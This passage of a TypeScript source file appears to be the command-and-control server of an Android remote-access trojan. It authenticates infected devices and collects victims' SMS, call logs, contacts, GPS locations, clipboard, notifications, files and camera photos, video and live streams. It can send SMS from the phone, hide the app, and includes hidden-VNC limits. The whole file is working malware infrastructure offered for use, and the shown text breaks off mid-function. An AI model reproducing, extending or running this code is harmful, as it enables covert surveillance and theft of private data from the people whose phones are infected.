import type { Server as HttpServer } from 'http';
import type { Socket } from 'socket.io';
import { Server as SocketIOServer } from 'socket.io';
import type { FastifyInstance } from 'fastify';
import crypto from 'crypto';
import geoip from 'geoip-lite';
import { getDb, dbHelpers } from '../db/index.js';
import { clients } from '../db/schema.js';
import { eq, and, sql, lt } from 'drizzle-orm';
import { getConfig } from '../config/index.js';
import { CMD, CMD_TO_DATA_TYPE, type CmdType } from '../types/index.js';
import { getMimeType, normalizePermissions, normalizeDeviceInfo, normalizeCalls, normalizeContacts, normalizeFileList } from '../utils/helpers.js';
import { log } from '../utils/logger.js';
import { verifySessionToken } from '../middleware/auth.js';

const MAX_TRANSFER_TOTAL_SIZE = 100 * 1024 * 1024;
const MAX_TRANSFER_CHUNKS = 5000;
const MAX_TRANSFER_CHUNK_SIZE = 10 * 1024 * 1024;
const MAX_SINGLE_BUFFER_SIZE = 10 * 1024 * 1024;
const MAX_HVNC_BINARY_SIZE = 1 * 1024 * 1024;
const MAX_HVNC_TOTAL_SIZE = 4 * 1024 * 1024;
const MAX_HVNC_CHUNKS_PER_FRAME = 64;
const HVNC_RATE_LIMIT_PER_SEC = 120;

interface TransferChunk {
  transferId: string;
  name: string;
  path?: string;
  channel: string;
  totalChunks: number;
  totalSize: number;
  chunks: Map<number, Buffer>;
  receivedAt: number;
}

class SocketService {
  private io!: SocketIOServer;
  private fastifyApp!: FastifyInstance;
  private sockets: Map<string, Socket> = new Map();
  private gpsTimers: Map<string, NodeJS.Timeout> = new Map();
  private transfers: Map<string, TransferChunk> = new Map();
  private deviceOwners: Map<string, string> = new Map();
  private hvncRate: Map<string, { count: number; windowStart: number }> = new Map();

  initialize(httpServer: HttpServer, fastifyApp: FastifyInstance): void {
    const config = getConfig();
    this.fastifyApp = fastifyApp;
    this.io = new SocketIOServer(httpServer, {
      pingInterval: config.socket.pingInterval,
      pingTimeout: config.socket.pingTimeout,
      maxHttpBufferSize: config.socket.maxHttpBufferSize,
      transports: config.socket.transports as any,
      cors: config.socket.cors as any,
    });
    this.io.use(async (socket, next) => {
      const isPanel = socket.handshake.query.admin === 'true';
      if (isPanel) {
        const token = socket.handshake.auth?.token as string || socket.handshake.query.token as string;
        if (!token) return next(new Error('Authentication required'));
        try {
          const sessionUser = await verifySessionToken(token);
          if (!sessionUser) return next(new Error('Invalid or expired session'));
          (socket as any).panelUser = sessionUser;
        } catch {
          return next(new Error('Invalid token'));
        }
        return next();
      }
      const id = socket.handshake.query.id as string;
      if (!id) return next(new Error('Client ID required'));
      const clientToken = socket.handshake.query.token as string || socket.handshake.auth?.token as string;
      let matchedUserId: string | null = null;
      let authenticated = false;
      const userSecrets = await dbHelpers.getAllDeviceSecrets();
      for (const { userId, deviceSecret } of userSecrets) {
        const a = Buffer.from(String(clientToken || ''));
        const b = Buffer.from(deviceSecret);
        if (a.length === b.length && a.length > 0 && crypto.timingSafeEqual(a, b)) {
          matchedUserId = userId;
          authenticated = true;
          break;
        }
      }
      if (!authenticated) {
        return next(new Error('Invalid device authentication token'));
      }
      (socket as any).builderUserId = matchedUserId;
      next();
    });
    this.io.on('connection', (socket) => {
      const isPanel = socket.handshake.query.admin === 'true';
      if (isPanel) {
        this.handlePanelConnection(socket);
      } else {
        this.handleConnection(socket).catch((err) => {
          log.error(`Socket connection error: ${err instanceof Error ? err.message : String(err)}`);
        });
      }
    });
  }

  private handlePanelConnection(socket: Socket): void {
    const user = (socket as any).panelUser;
    if (user.role === 'admin') {
      socket.join('admin');
    }
    socket.join(`user:${user.userId}`);
  }

  private async handleConnection(socket: Socket): Promise<void> {
    const id = socket.handshake.query.id as string;
    const model = socket.handshake.query.model as string || '';
    const manf = socket.handshake.query.manf as string || '';
    const release = socket.handshake.query.release as string || '';
    const builderUserId = (socket as any).builderUserId as string | null;
    const xff = socket.handshake.headers['x-forwarded-for'];
    const useXff = process.env.NODE_ENV === 'production' && !!xff;
    const rawIp = useXff
      ? (Array.isArray(xff) ? xff[0] : xff)
      : socket.handshake.address;
    const ip = (typeof rawIp === 'string' ? rawIp.split(',')[0] : String(rawIp)).trim();
    const geo = geoip.lookup(ip);
    const country = geo?.country || null;
    const city = geo?.city || null;
    const timezone = geo?.timezone || null;
    const oldSocket = this.sockets.get(id);
    if (oldSocket && oldSocket !== socket) {
      oldSocket.removeAllListeners('disconnect');
      oldSocket.disconnect(true);
    }
    const d = getDb();
    const existingRows = await d.select().from(clients).where(eq(clients.id, id)).limit(1);
    const existing = existingRows[0];
    if (existing?.ownerId && builderUserId && existing.ownerId !== builderUserId) {
      log.warn(`Socket: Rejecting device ${id}: owner: ${existing.ownerId}, token: ${builderUserId}`);
      socket.disconnect(true);
      return;
    }
    if (existing) {
      const updates: Record<string, unknown> = {
        ip, country, city, timezone,
        lastSeen: new Date().toISOString(),
        online: true,
        reconnectCount: sql`${clients.reconnectCount} + 1`,
        deviceModel: model, deviceBrand: manf, deviceVersion: release,
      };
      if (builderUserId && !existing.ownerId) {
        updates.ownerId = builderUserId;
      }
      await d.update(clients).set(updates).where(eq(clients.id, id));
      await this.ensureClientData(id);
    } else {
      await d.insert(clients).values({
        id, ip, country, city, timezone, online: true,
        ownerId: builderUserId || null,
        deviceModel: model, deviceBrand: manf, deviceVersion: release,
      });
      await this.ensureClientData(id);
    }
    this.sockets.set(id, socket);
    await dbHelpers.addLog('CONNECTION', 'CLIENT', `Client ${id} connected from ${ip}`, JSON.stringify({ ip, country, city, model, manf }));
    this.io.to('admin').emit('client:connect', { id, model, ip });
    const connectOwnerId = await dbHelpers.getDeviceOwnerId(id);
    if (connectOwnerId) {
      this.deviceOwners.set(id, connectOwnerId);
      this.io.to(`user:${connectOwnerId}`).emit('client:connect', { id, model, ip });
    }
    await this.runQueuedCommands(id);
    await this.restoreGpsPolling(id);
    this.setupHandlers(socket, id);
    socket.on('disconnect', () => {
      this.handleDisconnect(id, socket).catch((err) => {
        log.error(`Socket disconnect error: ${id}: ${err instanceof Error ? err.message : String(err)}`);
      });
    });
    socket.on('error', (err) => { log.error(`Socket err: ${id}: ${err instanceof Error ? err.message : String(err)}`); });
  }

  private async handleDisconnect(id: string, socket: Socket): Promise<void> {
    if (this.sockets.get(id) !== socket) return;
    const d = getDb();
    await d.update(clients).set({ online: false, lastSeen: new Date().toISOString() }).where(eq(clients.id, id));
    this.sockets.delete(id);
    this.deviceOwners.delete(id);
    this.hvncRate.delete(id);
    const timer = this.gpsTimers.get(id);
    if (timer) { clearInterval(timer); this.gpsTimers.delete(id); }
    for (const [transferId, transfer] of this.transfers) {
      if (transferId.startsWith(id + ':')) this.transfers.delete(transferId);
    }
    await dbHelpers.addLog('DISCONNECTION', 'CLIENT', `Client ${id} disconnected`);
    await dbHelpers.setClientData(id, 'notification_status', JSON.stringify(null));
    await dbHelpers.setClientData(id, 'mic_status', JSON.stringify(null));
    await dbHelpers.setClientData(id, 'wifi_error', JSON.stringify(null));
    this.io.to('admin').emit('client:disconnect', { id });
    const disconnectOwnerId = await dbHelpers.getDeviceOwnerId(id);
    if (disconnectOwnerId) this.io.to(`user:${disconnectOwnerId}`).emit('client:disconnect', { id });
  }

  private async ensureClientData(clientId: string): Promise<void> {
    const dataTypes = ['sms', 'calls', 'contacts', 'wifi', 'wifi_error', 'clipboard', 'notifications', 'notification_status', 'permissions', 'apps', 'gps', 'files', 'file_error', 'cameras', 'mic_status', 'queue'];
    for (const type of dataTypes) await dbHelpers.getOrCreateClientData(clientId, type);
  }

  private async saveFileToDb(clientId: string, fileType: string, buffer: Buffer, originalName: string): Promise<void> {
    await dbHelpers.addClientFile(clientId, fileType, originalName, getMimeType(originalName), buffer, buffer.length);
  }

  private async completeTransfer(id: string, transfer: TransferChunk, fileType: string, dataType: string): Promise<void> {
    const buffer = Buffer.concat(Array.from(transfer.chunks.entries()).sort(([a], [b]) => a - b).map(([, chunk]) => chunk));
    await this.saveFileToDb(id, fileType, buffer, transfer.name);
    await dbHelpers.addLog('DATA', dataType, `${dataType} (chunked) from ${id}`, JSON.stringify({ size: buffer.length, name: transfer.name }));
    this.transfers.delete(`${id}:${transfer.transferId}`);
    const dataTypeLower = dataType.toLowerCase();
    const ownerId = await dbHelpers.getDeviceOwnerId(id);
    if (ownerId) {
      this.io.to('admin').to(`user:${ownerId}`).emit('client:data', { id, dataType: dataTypeLower });
    } else {
      this.io.to('admin').emit('client:data', { id, dataType: dataTypeLower });
    }
  }

  private validateTransferStart(totalChunks: number, totalSize: number): boolean {
    if (totalSize < 0 || totalSize > MAX_TRANSFER_TOTAL_SIZE) return false;
    if (totalChunks <= 0 || totalChunks > MAX_TRANSFER_CHUNKS) return false;
    return true;
  }

  private validateTransferChunk(chunkData: string): boolean {
    const decodedSize = Math.ceil(chunkData.length * 0.75);
    return decodedSize <= MAX_TRANSFER_CHUNK_SIZE;
  }

  private async markCommandResponded(clientId: string, cmdType: CmdType, summary?: string): Promise<void> {
    const ids = await dbHelpers.markAllPendingCommandsResponded(clientId, cmdType, summary);
    for (const id of ids) {
      await this.broadcastToDeviceOwner(clientId, 'client:command', { id: clientId, commandId: id, status: 'responded', dataType: CMD_TO_DATA_TYPE[cmdType], summary });
    }
  }

  private setupHandlers(socket: Socket, id: string): void {
    const d = getDb();
    const broadcastData = async (dataType: string) => {
      this.io.to('admin').emit('client:data', { id, dataType });
      const ownerId = await dbHelpers.getDeviceOwnerId(id);
      if (ownerId) this.io.to(`user:${ownerId}`).emit('client:data', { id, dataType });
    };
    socket.on(CMD.SMS, async (data: any) => {
      try {
        if (data.smslist) {
          const normalizedSms = (data.smslist as any[]).map((sms: any) => ({
            ...sms,
            date: typeof sms.date === 'string' && /^\d+$/.test(sms.date)
              ? new Date(parseInt(sms.date)).toISOString()
              : (sms.date || new Date().toISOString()),
            type: typeof sms.type === 'number' ? sms.type : (typeof sms.type === 'string' ? parseInt(sms.type) || 0 : 0),
          }));
          await dbHelpers.setClientData(id, 'sms', JSON.stringify(normalizedSms));
          await dbHelpers.addLog('DATA', 'SMS', `SMS data received from ${id}`, JSON.stringify({ count: data.total || data.smslist.length }));
          await this.markCommandResponded(id, CMD.SMS, `${data.total || data.smslist.length} messages`);
          await broadcastData('sms');
        }
        if (data.action === 'sendSMS' && data.success) {
          const to = String(data.to || '');
          const body = String(data.sms || data.body || data.message || '');
          if (to) {
            try {
              const smsData = JSON.parse(await dbHelpers.getOrCreateClientData(id, 'sms'));
              if (Array.isArray(smsData)) {
                smsData.unshift({ address: to, body, date: new Date().toISOString(), type: 2 });
                if (smsData.length > 500) smsData.splice(500);
                await dbHelpers.setClientData(id, 'sms', JSON.stringify(smsData));
                await broadcastData('sms');
              }
            } catch (persistErr: unknown) {
              log.error(`SMS persist failed: ${id}: ${persistErr instanceof Error ? persistErr.message : String(persistErr)}`);
            }
          }
          await dbHelpers.addLog('COMMAND', 'SMS', `SMS sent from ${id}`);
          await this.markCommandResponded(id, CMD.SMS, 'SMS sent');
        }
        if (data.action === 'sendSMS' && data.error) {
          await dbHelpers.addLog('ERROR', 'SMS', `SMS send failed from ${id}: ${data.error}`);
          await this.markCommandResponded(id, CMD.SMS, `SMS failed: ${data.error}`);
          await this.broadcastToDeviceOwner(id, 'client:data', { id, dataType: 'sms_status', status: 'error', error: data.error });
        }
      } catch (err: unknown) { log.error(`SMS: ${err instanceof Error ? err.message : String(err)}`); }
    });
    socket.on(CMD.CALLS, async (data: any) => {
      try {
        if (data.callsList) {
          const normalized = normalizeCalls(data);
          await dbHelpers.setClientData(id, 'calls', JSON.stringify(normalized));
          await dbHelpers.addLog('DATA', 'CALLS', `Call logs received from ${id}`, JSON.stringify({ count: data.total || data.callsList.length }));
          await this.markCommandResponded(id, CMD.CALLS, `${data.total || data.callsList.length} calls`);
          await broadcastData('calls');
        }
      } catch (err: unknown) { log.error(`Calls: ${err instanceof Error ? err.message : String(err)}`); }
    });
    socket.on(CMD.CONTACTS, async (data: any) => {
      try {
        if (data.contactsList) {
          const normalized = normalizeContacts(data);
          await dbHelpers.setClientData(id, 'contacts', JSON.stringify(normalized));
          await dbHelpers.addLog('DATA', 'CONTACTS', `Contacts received from ${id}`, JSON.stringify({ count: data.total || data.contactsList.length }));
          await this.markCommandResponded(id, CMD.CONTACTS, `${data.total || data.contactsList.length} contacts`);
          await broadcastData('contacts');
        }
      } catch (err: unknown) { log.error(`Contacts: ${err instanceof Error ? err.message : String(err)}`); }
    });
    socket.on(CMD.LOCATION, async (data: any) => {
      try {
        const locList = Array.isArray(data.locations) ? data.locations
          : Array.isArray(data.locationList) ? data.locationList
          : null;
        if (locList && locList.length > 0) {
          const gpsData = JSON.parse(await dbHelpers.getOrCreateClientData(id, 'gps'));
          for (const loc of locList) {
            const lat = Number(loc.latitude);
            const lng = Number(loc.longitude);
            if (!Number.isFinite(lat) || !Number.isFinite(lng)) continue;
            const rawTime = loc.timestamp || loc.time || Date.now();
            gpsData.push({
              latitude: lat, longitude: lng, accuracy: loc.accuracy,
              speed: loc.speed, provider: loc.provider,
              time: typeof rawTime === 'number' ? new Date(rawTime).toISOString() : String(rawTime),
            });
          }
          if (gpsData.length > 500) gpsData.splice(0, gpsData.length - 500);
          await dbHelpers.setClientData(id, 'gps', JSON.stringify(gpsData));
          await dbHelpers.addLog('DATA', 'GPS', `GPS locations from ${id}`, JSON.stringify({ count: locList.length }));
          await this.markCommandResponded(id, CMD.LOCATION, `${locList.length} locations`);
          await broadcastData('gps');
          return;
        }
        if (data.enabled === false || (data.latitude === undefined && data.longitude === undefined)) {
          await dbHelpers.addLog('DATA', 'GPS', `GPS unavailable from ${id}: ${data.error || 'No location'}`);
          await this.markCommandResponded(id, CMD.LOCATION, data.error || 'No location');
          await broadcastData('gps');
          return;
        }
        const lat = Number(data.latitude);
        const lng = Number(data.longitude);
        if (!Number.isFinite(lat) || !Number.isFinite(lng) || lat < -90 || lat > 90 || lng < -180 || lng > 180) {
          await dbHelpers.addLog('ERROR', 'GPS', `Invalid GPS data from ${id}: lat=${data.latitude}, lng=${data.longitude}`);
          await this.markCommandResponded(id, CMD.LOCATION, 'Invalid location data');
          return;
        }
        const gpsData = JSON.parse(await dbHelpers.getOrCreateClientData(id, 'gps'));
        if (gpsData.length > 0) {
          const last = gpsData[gpsData.length - 1];
          const dist = Math.sqrt(Math.pow(lat - last.latitude, 2) + Math.pow(lng - last.longitude, 2)) * 111000;
          const ageMs = Date.now() - new Date(last.time).getTime();
          if (dist < 5 && ageMs < 10000) {
            await this.markCommandResponded(id, CMD.LOCATION, `${lat.toFixed(4)}, ${lng.toFixed(4)}`);
            await broadcastData('gps');
            return;
          }
        }
        const rawTime = data.timestamp || data.time || Date.now();
        const isoTime = typeof rawTime === 'number' ? new Date(rawTime).toISOString() : String(rawTime);
        const entry: Record<string, unknown> = {
          latitude: lat, longitude: lng, accuracy: data.accuracy,
          speed: data.speed, provider: data.provider, time: isoTime,
        };
        if (data.altitude != null) entry.altitude = data.altitude;
        if (data.bearing != null) entry.bearing = data.bearing;
        if (data.isMock === true) entry.isMock = true;
        gpsData.push(entry);
        const MAX_GPS_ENTRIES = 500;
        if (gpsData.length > MAX_GPS_ENTRIES) {
          gpsData.splice(0, gpsData.length - MAX_GPS_ENTRIES);
        }
        await dbHelpers.setClientData(id, 'gps', JSON.stringify(gpsData));
        await d.update(clients).set({
          lastSeen: new Date().toISOString(),
        }).where(eq(clients.id, id));
        await dbHelpers.addLog('DATA', 'GPS', `GPS location from ${id}`, JSON.stringify({ lat, lng }));
        await this.markCommandResponded(id, CMD.LOCATION, `${lat.toFixed(4)}, ${lng.toFixed(4)}`);
        await broadcastData('gps');
      } catch (err: unknown) { log.error(`GPS: ${err instanceof Error ? err.message : String(err)}`); }
    });
    socket.on(CMD.WIFI, async (data: any) => {
      try {
        const networks = data.networks || data.wifiList || data.list;
        if (networks) {
          await dbHelpers.setClientData(id, 'wifi', JSON.stringify(networks));
          await dbHelpers.setClientData(id, 'wifi_error', JSON.stringify(null));
          await dbHelpers.addLog('DATA', 'WIFI', `WiFi data from ${id}`, JSON.stringify({ count: data.total || networks.length }));
          await this.markCommandResponded(id, CMD.WIFI, `${data.total || networks.length} networks`);
          await broadcastData('wifi');
        }
        if (data.error) {
          await dbHelpers.setClientData(id, 'wifi', JSON.stringify([]));
          await dbHelpers.setClientData(id, 'wifi_error', JSON.stringify({ error: data.error, timestamp: Date.now() }));
          await dbHelpers.addLog('ERROR', 'WIFI', `WiFi scan error from ${id}: ${data.error}`);
          await this.markCommandResponded(id, CMD.WIFI, data.error);
          await broadcastData('wifi');
        }
      } catch (err: unknown) { log.error(`WiFi: ${err instanceof Error ? err.message : String(err)}`); }
    });
    socket.on(CMD.NOTIFICATIONS, async (data: any) => {
      try {
        if (data.enabled !== undefined) {
          await dbHelpers.setClientData(id, 'notification_status', JSON.stringify({ enabled: data.enabled, connected: !!data.connected }));
          await this.markCommandResponded(id, CMD.NOTIFICATIONS, data.enabled ? 'Enabled' : 'Disabled');
          await broadcastData('notifications');
        }
        if (data.notificationStatus) {
          await dbHelpers.setClientData(id, 'notification_status', JSON.stringify({
            enabled: data.notificationStatus.enabled !== undefined ? data.notificationStatus.enabled : true,
            connected: data.notificationStatus.connected !== undefined ? data.notificationStatus.connected : true,
          }));
          await broadcastData('notifications');
        }
        const notifList = Array.isArray(data.notifications) ? data.notifications
          : Array.isArray(data.list) ? data.list
          : null;
        if (notifList) {
          const notifications = JSON.parse(await dbHelpers.getOrCreateClientData(id, 'notifications'));
          for (const n of notifList) {
            const rawTs = n.timestamp || n.postTime || Date.now();
            const tsStr = typeof rawTs === 'number' ? new Date(rawTs).toISOString() : String(rawTs);
            notifications.push({
              appName: n.appName, title: n.title,
              content: n.content, timestamp: tsStr,
              ongoing: n.ongoing, clearable: n.clearable,
              category: n.category, initial: n.initial,
            });
          }
          if (notifications.length > 500) notifications.splice(0, notifications.length - 500);
          await dbHelpers.setClientData(id, 'notifications', JSON.stringify(notifications));
          await dbHelpers.addLog('DATA', 'NOTIFICATIONS', `${notifList.length} notifications from ${id}`);
          await broadcastData('notifications');
          return;
        }
        const notification = data;
        if ((notification.appName || notification.title) && !data.enabled && !data.removed) {
          const notifications = JSON.parse(await dbHelpers.getOrCreateClientData(id, 'notifications'));
          const rawTs = notification.timestamp || notification.postTime || Date.now();
          const tsStr = typeof rawTs === 'number' ? new Date(rawTs).toISOString() : String(rawTs);
          const notifId = notification.id != null ? String(notification.id) : '';
          const notifPkg = notification.packageName || notification.appName || '';
          const isDuplicate = notifId && notifPkg && Array.isArray(notifications) &&
            notifications.some((n: any) =>
              String(n.id || '') === notifId &&
              (n.packageName || n.appName) === notifPkg
            );
          if (!isDuplicate) {
            notifications.push({
              id: notifId || undefined,
              packageName: notifPkg || undefined,
              appName: notification.appName, title: notification.title,
              content: notification.content, timestamp: tsStr,
              ongoing: notification.ongoing, clearable: notification.clearable,
              category: notification.category, initial: notification.initial,
            });
            if (notifications.length > 500) notifications.splice(0, notifications.length - 500);
            await dbHelpers.setClientData(id, 'notifications', JSON.stringify(notifications));
            await dbHelpers.addLog('DATA', 'NOTIFICATIONS', `Notification from ${id}`);
            await broadcastData('notifications');
          }
        }
        if (data.removed) {
          await dbHelpers.addLog('DATA', 'NOTIFICATIONS', `Notification removed on ${id}: ${data.packageName || 'unknown'}`);
          try {
            const notifications = JSON.parse(await dbHelpers.getOrCreateClientData(id, 'notifications'));
            if (Array.isArray(notifications) && notifications.length > 0) {
              const removedTime = data.postTime || data.timestamp || Date.now();
              const removedId = data.id != null ? String(data.id) : '';
              const removedPkg = data.packageName || '';
              const filtered = notifications.filter((n: any) => {
                if (removedId && removedPkg && String(n.id || '') === removedId && (n.packageName || n.appName) === removedPkg) {
                  return false;
                }
                if (!removedId && n.appName === data.packageName) {
                  const notifTime = n.timestamp ? new Date(n.timestamp).getTime() : 0;
                  if (Math.abs(notifTime - removedTime) < 5000) return false;
                }
                return true;
              });
              if (filtered.length < notifications.length) {
                await dbHelpers.setClientData(id, 'notifications', JSON.stringify(filtered));
                await broadcastData('notifications');
              }
            }
          } catch (persistErr: unknown) {
            log.error(`Notif remove failed: ${id}: ${persistErr instanceof Error ? persistErr.message : String(persistErr)}`);
          }
        }
      } catch (err: unknown) { log.error(`Notif: ${err instanceof Error ? err.message : String(err)}`); }
    });
    socket.on(CMD.CLIPBOARD, async (data: any) => {
      try {
        const clipboard = JSON.parse(await dbHelpers.getOrCreateClientData(id, 'clipboard'));
        const items = Array.isArray(data.clipboardList) ? data.clipboardList
          : Array.isArray(data.list) ? data.list
          : null;
        if (items) {
          for (const item of items) {
            const text = item.text || item.content || '';
            if (!text || text.trim().length === 0) continue;
            clipboard.push({
              text,
              length: item.length || text.length,
              label: item.label, mimeType: item.mimeType,
              timestamp: typeof (item.timestamp || item.time) === 'number'
                ? new Date(item.timestamp || item.time).toISOString()
                : (item.timestamp || item.time || new Date().toISOString()),
            });
          }
        } else {
          const text = data.text || data.content || '';
          if (text && text.trim().length > 0) {
            clipboard.push({
              text,
              length: data.length || text.length,
              label: data.label, mimeType: data.mimeType,
              timestamp: data.timestamp || data.time || new Date().toISOString(),
            });
          }
        }
        if (clipboard.length > 200) clipboard.splice(0, clipboard.length - 200);
        await dbHelpers.setClientData(id, 'clipboard', JSON.stringify(clipboard));
        await dbHelpers.addLog('DATA', 'CLIPBOARD', `Clipboard data from ${id}`);
        await this.markCommandResponded(id, CMD.CLIPBOARD, 'Clipboard updated');
        await broadcastData('clipboard');
      } catch (err: unknown) { log.error(`Clipboard: ${err instanceof Error ? err.message : String(err)}`); }
    });
    socket.on(CMD.APPS, async (data: any) => {
      try {
        const apps = data.apps || data.appsList || data.list;
        if (apps) {
          const normalized = Array.isArray(apps) ? apps : [];
          await dbHelpers.setClientData(id, 'apps', JSON.stringify(normalized));
          await dbHelpers.addLog('DATA', 'APPS', `Apps list from ${id}`, JSON.stringify({ count: data.total || normalized.length }));
          await this.markCommandResponded(id, CMD.APPS, `${data.total || normalized.length} apps`);
          await broadcastData('apps');
        }
      } catch (err: unknown) { log.error(`Apps: ${err instanceof Error ? err.message : String(err)}`); }
    });
    socket.on(CMD.PERMISSIONS, async (data: any) => {
      try {
        const perms = normalizePermissions(data);
        await dbHelpers.setClientData(id, 'permissions', JSON.stringify(perms));
        await dbHelpers.addLog('DATA', 'PERMISSIONS', `Permissions from ${id}`, JSON.stringify({ count: perms.length }));
        await this.markCommandResponded(id, CMD.PERMISSIONS, `${perms.length} permissions`);
        await broadcastData('permissions');
      } catch (err: unknown) { log.error(`Permissions: ${err instanceof Error ? err.message : String(err)}`); }
    });
    socket.on(CMD.PERM_CHECK, async (data: any) => {
      try {
        const perms = JSON.parse(await dbHelpers.getOrCreateClientData(id, 'permissions'));
        const idx = perms.findIndex((p: any) => p.permission === data.permission);
        if (idx >= 0) perms[idx].allowed = data.allowed;
        else perms.push({ permission: data.permission, allowed: data.allowed });
        await dbHelpers.setClientData(id, 'permissions', JSON.stringify(perms));
        await this.markCommandResponded(id, CMD.PERM_CHECK, `${data.permission}: ${data.allowed ? 'granted' : 'denied'}`);
        await broadcastData('permissions');
      } catch (err: unknown) { log.error(`PermCheck: ${err instanceof Error ? err.message : String(err)}`); }
    });
    socket.on(CMD.INFO, async (data: Record<string, unknown>) => {
      try {
        const normalized = normalizeDeviceInfo(data);
        const updates: Record<string, unknown> = { deviceInfo: JSON.stringify(normalized) };
        if (data.model || data.brand) {
          updates.deviceModel = data.model as string;
          updates.deviceBrand = data.brand as string;
          updates.deviceVersion = (data.androidVersion || data.version) as string;
        }
        await d.update(clients).set(updates).where(eq(clients.id, id));
        await dbHelpers.addLog('DATA', 'DEVICE', `Device info from ${id}`);
        await this.markCommandResponded(id, CMD.INFO, 'Device info updated');
        await this.broadcastToDeviceOwner(id, 'client:update', { id, dataType: 'info' });
      } catch (err: unknown) { log.error(`Info: ${err instanceof Error ? err.message : String(err)}`); }
    });
    socket.on(CMD.FASON, async (data: any) => {
      try {
        const hidden = !!data.hidden;
        await d.update(clients).set({ fasonHidden: hidden }).where(eq(clients.id, id));
        await dbHelpers.addLog('DATA', 'FASON', `App ${hidden ? 'hidden' : 'shown'} on ${id}`);
        await this.markCommandResponded(id, CMD.FASON, hidden ? 'Hidden' : 'Shown');
        await this.broadcastToDeviceOwner(id, 'client:update', { id, dataType: 'fason' });
      } catch (err: unknown) { log.error(`Fason: ${err instanceof Error ? err.message : String(err)}`); }
    });
    socket.on(CMD.CAMERA, async (data: any) => {
      try {
        const camList = data.camList || (Array.isArray(data.cameras) ? data.cameras : null);
        if (camList) {
          const camData = Array.isArray(data.list) ? data.list : camList;
          await d.update(clients).set({ cameraPermission: data.hasPermission !== undefined ? !!data.hasPermission : (data.permission !== undefined ? !!data.permission : true) }).where(eq(clients.id, id));
          await dbHelpers.setClientData(id, 'cameras', JSON.stringify(camData));
          await dbHelpers.addLog('DATA', 'CAMERA', `Camera list from ${id}`, JSON.stringify({ count: camData.length }));
          await this.markCommandResponded(id, CMD.CAMERA, `${camData.length} cameras`);
          await broadcastData('camera');
        } else if (data.type === 'download_start') {
          if (!this.validateTransferStart(data.totalChunks, data.totalSize)) { log.warn(`Socket: Camera transfer too large: ${id}`); return; }
          this.transfers.set(`${id}:${data.transferId}`, {
            transferId: data.transferId, name: data.name || `capture_${Date.now()}.jpg`,
            channel: CMD.CAMERA, totalChunks: data.totalChunks, totalSize: data.totalSize,
            chunks: new Map(), receivedAt: Date.now(),
          });
          await this.broadcastToDeviceOwner(id, 'client:transfer', { id, transferId: data.transferId, name: data.name, totalChunks: data.totalChunks, totalSize: data.totalSize, progress: 0 });
        } else if (data.type === 'download_chunk') {
          const transferId = `${id}:${data.transferId}`;
          const transfer = this.transfers.get(transferId);
          if (transfer) {
            if (!this.validateTransferChunk(data.chunkData)) { log.warn(`Socket: Camera chunk too large: ${id}`); this.transfers.delete(transferId); return; }
            transfer.chunks.set(data.chunkIndex, Buffer.from(data.chunkData, 'base64'));
            const progress = Math.round((transfer.chunks.size / transfer.totalChunks) * 100);
            await this.broadcastToDeviceOwner(id, 'client:transfer', { id, transferId: data.transferId, name: transfer.name, totalChunks: transfer.totalChunks, totalSize: transfer.totalSize, progress });
            if (transfer.chunks.size === transfer.totalChunks) {
              const isVideo = transfer.name && transfer.name.endsWith('.mp4');
              await this.completeTransfer(id, transfer, isVideo ? 'video' : 'photo', 'CAMERA');
              await this.markCommandResponded(id, CMD.CAMERA, isVideo ? 'Video recorded' : 'Photo captured');
            }
          }
        } else if (data.type === 'download_end') {
          this.transfers.delete(`${id}:${data.transferId}`);
          if (data.error) {
            await dbHelpers.addLog('ERROR', 'CAMERA', `Camera transfer failed from ${id}: ${data.error}`);
            await this.markCommandResponded(id, CMD.CAMERA, `Transfer failed: ${data.error}`);
          }
        } else if (data.streamFrame === true) {
          if (data.status === 'streaming' || data.status === 'stopped') {
            await this.broadcastToDeviceOwner(id, 'client:data', { id, dataType: 'camera', streamStatus: data.status, cameraId: data.cameraId });
            if (data.status === 'streaming') {
              await this.markCommandResponded(id, CMD.CAMERA, 'Stream started');
            } else {
              await this.markCommandResponded(id, CMD.CAMERA, 'Stream stopped');
            }
          } else if (typeof data.buffer === 'string') {
            if (data.buffer.length > MAX_SINGLE_BUFFER_SIZE * 1.34) return;
            await this.broadcastToDeviceOwnerBinary(id, 'client:camera_stream', { id, cameraId: data.cameraId, timestamp: data.timestamp }, Buffer.from(data.buffer, 'base64'));
          }
        } else if (data.status === 'recording') {
          await dbHelpers.addLog('DATA', 'CAMERA', `Video recording started from ${id}`, JSON.stringify({ cameraId: data.cameraId }));
          await this.broadcastToDeviceOwner(id, 'client:data', { id, dataType: 'camera', videoStatus: 'recording', cameraId: data.cameraId });
        } else if (data.status === 'stopped') {
          await dbHelpers.addLog('DATA', 'CAMERA', `Video recording stopped from ${id}`);
          await this.broadcastToDeviceOwner(id, 'client:data', { id, dataType: 'camera', videoStatus: 'stopped' });
        } else if (data.image === false && data.error) {
          await dbHelpers.addLog('ERROR', 'CAMERA', `Camera error from ${id}: ${data.error}`);
          await this.markCommandResponded(id, CMD.CAMERA, data.error);
          await this.broadcastToDeviceOwner(id, 'client:data', { id, dataType: 'camera', videoStatus: 'error', cameraId: data.cameraId, error: data.error });
        } else if (typeof data.buffer === 'string' && data.buffer.length > 0) {
          if (data.buffer.length > MAX_SINGLE_BUFFER_SIZE * 1.34) { log.warn(`Socket: Camera buffer too large: ${id}`); return; }
          const buffer = Buffer.from(data.buffer, 'base64');
          const fileName = data.name || `capture_${Date.now()}.jpg`;
          const isVideo = fileName.endsWith('.mp4');
          await this.saveFileToDb(id, isVideo ? 'video' : 'photo', buffer, fileName);
          await dbHelpers.addLog('DATA', 'CAMERA', `${isVideo ? 'Video' : 'Photo'} captured from ${id}`, JSON.stringify({ size: buffer.length }));
          await this.markCommandResponded(id, CMD.CAMERA, isVideo ? 'Video captured' : 'Photo captured');
          await broadcastData('camera');
        }
      } catch (err: unknown) { log.error(`Camera: ${err instanceof Error ? err.message : String(err)}`); }
    });
    socket.on(CMD.FILES, async (data: any) => {
      try {
        if (data.type === 'list' || (Array.isArray(data.list) && !data.type)) {
          const normalizedList = normalizeFileList(data.list || []);
          await dbHelpers.setClientData(id, 'files', JSON.stringify(normalizedList));
          await d.update(clients).set({ currentPath: data.path || '' }).where(eq(clients.id, id));
          await dbHelpers.setClientData(id, 'file_error', JSON.stringify(null));
          await dbHelpers.addLog('DATA', 'FILES', `File list from ${id}`, JSON.stringify({ path: data.path, count: normalizedList.length }));
          await this.markCommandResponded(id, CMD.FILES, `${normalizedList.length} files`);
          await broadcastData('files');
        } else if (data.type === 'download') {
          if (typeof data.buffer !== 'string' || data.buffer.length === 0) return;
